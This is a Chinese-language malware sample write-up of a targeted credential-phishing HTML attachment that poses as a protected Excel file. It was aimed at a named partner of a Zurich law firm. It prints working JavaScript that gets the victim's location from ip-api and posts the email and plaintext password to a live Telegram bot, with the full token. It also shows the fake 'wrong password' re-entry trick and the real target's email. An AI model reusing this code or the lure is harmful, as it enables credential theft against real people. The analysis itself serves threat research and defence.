# [sample] Web 定向瑞士律所 Excel 加密表钓鱼 HTML（Firebase 图床 + ip-api + Telegram Bot 实时回传实样）

* **攻击类型**：Web 凭据钓鱼（Credential Phishing）· 定向鱼叉式离线 HTML 附件伪装加密 Excel 采购单 + 合法云图床与 Telegram Bot API 无后端实时回传 + 双次报错重输诱导
* **活跃时间与地区**：首次捕获于 2024-08-14（来源池 `live_malwarebazaar`）；精准定向针对瑞士苏黎世知名律所合伙人（`urs.lustenberger@lgpartner.ch`）；单样本文件大小 `7,931` 字节
* **涉事软件与样本**：
  * **原始交付文件名与标题**：`BLINV-67667466666.xlxs  (8).HtM`（`<title>`：`Protected File Sign In`）
  * **恶意家族**：`Excel-TelegramBot-Targeted-Phish`
  * **伪装品牌与产品**：`ExcelOffice`（云端加密 Excel 提单/采购单文档）
  * **硬编码预填目标邮箱**：`urs.lustenberger@lgpartner.ch`（变量 `assignDOCto`）
  * **视觉资产托管（Google Firebase Storage）**：`hxxps://firebasestorage[.]googleapis[.]com/v0/b/png-images-481bb[.]appspot[.]com/o/poimagebackground[.]jpg?alt=media&token=722f52de-0bf6-41ea-903b-aabfdb8b4e60` 与 `excellogo[.]png`
  * **受害者 IP 地理画像接口**：`hxxp://ip-api[.]com/json`
  * **凭据回传通道（Telegram Bot API）**：`hxxps://api[.]telegram[.]org/bot7197943662:AAEUr6NBflyBbaty69NdwtA0DQgVrhyb7RI/sendMessage`（`chat_id`：`6649335923`）
  * **预设跳出域名列表**：`microsoft[.]com`、`office[.]com`、`live[.]com`
  * **关联父级事件**：`[事件] Sneaky 2FA Telegram机器人驱动M365 AiTM与BitB伪造弹窗钓鱼`
  * **SHA-256**：`92f42c59dadb796558920c6342f74b448e1deb257296cd1ae654a3165cfe689e`
  * **本地样本总库路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/Excel-TelegramBot-Targeted-Phish_92f42c59dadb_92f42c59dadb796558920c6342f74b448e1deb257296cd1ae654a3165cfe689e.zip`；`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/Excel-TelegramBot-Targeted-Phish_92f42c59dadb7965.htm`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：海运提单双扩展名 HTML 附件投递与打开

* **行为序列与强迫交互**：
  1. 攻击者以海运提单发票（BLINV）为诱饵主题，向瑞士苏黎世律所目标发送带有错拼双扩展名的离线 HTML 附件 `BLINV-67667466666.xlxs  (8).HtM`。
  2. 受害者在本地浏览器打开该文件后，页面通过 CSS `background-image` 全屏拉取托管在 Google Firebase Storage 上的模糊采购单背景图 `poimagebackground.jpg`，并伴随 0.5 秒水平滑入动画（`@keyframes slideIn`）弹出居中登录卡片。
* **真实诱骗原话 / 界面文案**：原文未披露投递邮件正文具体话术；浏览器标签页标题显示 `"Protected File Sign In"`（受保护文件登录）。

#### 阶段 2：预填目标身份与假冒 ExcelOffice 登录弹窗诱导

* **行为序列与强迫交互**：
  1. 页面首行脚本即硬编码目标邮箱 `var assignDOCto = "urs.lustenberger@lgpartner.ch";`，并在 `DOMContentLoaded` 事件中将其自动填入 `#email` 输入框（同时兼容从 URL 查询参数 `?email=` 动态读取覆盖）。
  2. 卡片顶部加载 Firebase Storage 托管的 `excellogo.png` 图标，正文声称文件受 `ExcelOffice` 保护，必须登录云端账号才可解锁访问，下方提供 `Password` 输入框与绿色 `View` 按钮。
* **真实诱骗原话 / 界面文案**：

> **【假冒 ExcelOffice 文件保护登录卡片文案】**
> * 主标题：`"This File is Protected by ExcelOffice"`（此文件受 ExcelOffice 保护）
> * 引导副标题：`"Please sign in to Cloud to access the file."`（请登录云端以访问该文件。）
> * 输入框占位符 / 预填值：`"Username"`（用户名，预填 `urs.lustenberger@lgpartner.ch`）、`"Password"`（密码）
> * 提交按钮：`"View"`（查看；提交异步请求期间切换为 `"Loading..."`）

![阶段 2 实景（本机实拍，SHA-256 前缀 92f42c59dadb）：脱机浏览器打开后呈现居中白底圆角卡片，因脱机环境无法拉取外部 Firebase 图标而显示 "ExcelOffice Logo" 破损占位符，正文展示 "This File is Protected by ExcelOffice" 与 "Please sign in to Cloud to access the file."，邮箱框预填 urs.lustenberger@lgpartner.ch，下方为 Password 输入框与绿色 View 按钮](../../assets/samples/web/92f42c59dadb_offline_browser.png)

#### 阶段 3：IP 地理画像采集、Telegram Bot 实时外传与双次报错重输

* **行为序列与强迫交互**：
  1. 受害者键入密码点击 `View` 后，脚本拦截表单默认提交，将按钮文案切换为 `"Loading..."`，先异步请求 `hxxp://ip-api[.]com/json` 提取受害者所在国家、城市与公网 IP 地址。
  2. 脚本随即把邮箱、明文密码与地理画像拼接成字符串，通过 `fetch` 向硬编码的 Telegram Bot API（`bot7197943662:...` / `chat_id: 6649335923`）发送 POST 请求，实时推送至攻击者 Telegram 会话。
  3. 无论密码是否真实有效，只要提交次数 `signInAttempts <= 2`，脚本都会调用 `showError()` 清空 `#password` 输入框并在浅红色报错条展示 3 秒错误提示，迫使受害者怀疑手误并再次输入核验密码，从而同时捕获真实密码及潜在备用密码。
* **真实诱骗原话 / 界面文案**：

> **【交互加载与伪造报错提示文案】**
> * 加载状态：`"Loading..."`（正在加载…）
> * 故意触发的错误提示（前 2 次提交必现）：`"Wrong password. Please try again."`（密码错误，请重试。）
> * 异常兜底错误提示（外传请求失败时触发）：`"Failed to submit form. Please try again."`（表单提交失败，请重试。）

#### 阶段 4：三次提交后旋转加载并企图跳转微软官网

* **行为序列与强迫交互**：
  1. 当提交次数达到第 3 次（`signInAttempts === 3`）时，页面隐藏错误提示并显示旋转加载指示器 `.spinner`，设定 1500 毫秒延时后执行重定向，企图将受害者引导至 `microsoft.com`、`office.com` 或 `live.com` 以掩盖钓鱼痕迹（实际样本 JS 中因作者误写了未定义的 `randomRedirect` 变量导致该跳转未能正常生效）。
* **真实诱骗原话 / 界面文案**：本阶段无额外新增文字提示，仅显示旋转等待动画。

---

### 真实样本静态逆向与代码对抗特征

* **高价值靶向预填与双云白域基础设施**：样本不自建任何钓鱼域与后端接收服务器，视觉图片托管在 `firebasestorage[.]googleapis[.]com`，IP 探测使用 `ip-api[.]com`，凭据回传直连 `api[.]telegram[.]org`，全部借助高信誉第三方合法服务传输：

```javascript
var assignDOCto = "urs.lustenberger@lgpartner.ch";
...
// Fetching IP location
const ipResponse = await fetch('http://ip-api.com/json');
const ipData = await ipResponse.json();
const location = `Country: ${ipData.country}, City: ${ipData.city}, IP: ${ipData.query}`;

// Preparing message to send
const message = `Login attempt for ${email} with password ${password}. Location: ${location}`;

const telegramAPI = 'https://api.telegram.org/bot7197943662:AAEUr6NBflyBbaty69NdwtA0DQgVrhyb7RI/sendMessage';
const response = await fetch(telegramAPI, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
        chat_id: '6649335923',
        text: message
    })
});
```

* **双次强制报错重输闭环**：通过递增计数器 `signInAttempts` 控制前两次提交必弹错误并清空密码框，3 秒后自动隐藏错误条，引导受害者反复提交确认：

```javascript
if (signInAttempts <= 2) {
    showError(errorContainer, 'Wrong password. Please try again.');
}
...
function showError(errorContainer, message) {
    errorContainer.textContent = message;
    errorContainer.style.display = 'block';
    document.getElementById('password').value = '';
    setTimeout(() => {
        errorContainer.style.display = 'none';
    }, 3000);
}
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无（本篇为基于本地在野捕获实样字节级逆向的独立样本分析档案，样本来源池为 `live_malwarebazaar`）
* **真实下载样本**：
  * `MalwareBazaar` 捕获实样（`live_malwarebazaar`，`2024-08-14`）｜完整 SHA-256：`92f42c59dadb796558920c6342f74b448e1deb257296cd1ae654a3165cfe689e`
  * 本地归档路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/Excel-TelegramBot-Targeted-Phish_92f42c59dadb_92f42c59dadb796558920c6342f74b448e1deb257296cd1ae654a3165cfe689e.zip`
  * 本地解包载荷路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/Excel-TelegramBot-Targeted-Phish_92f42c59dadb7965.htm`
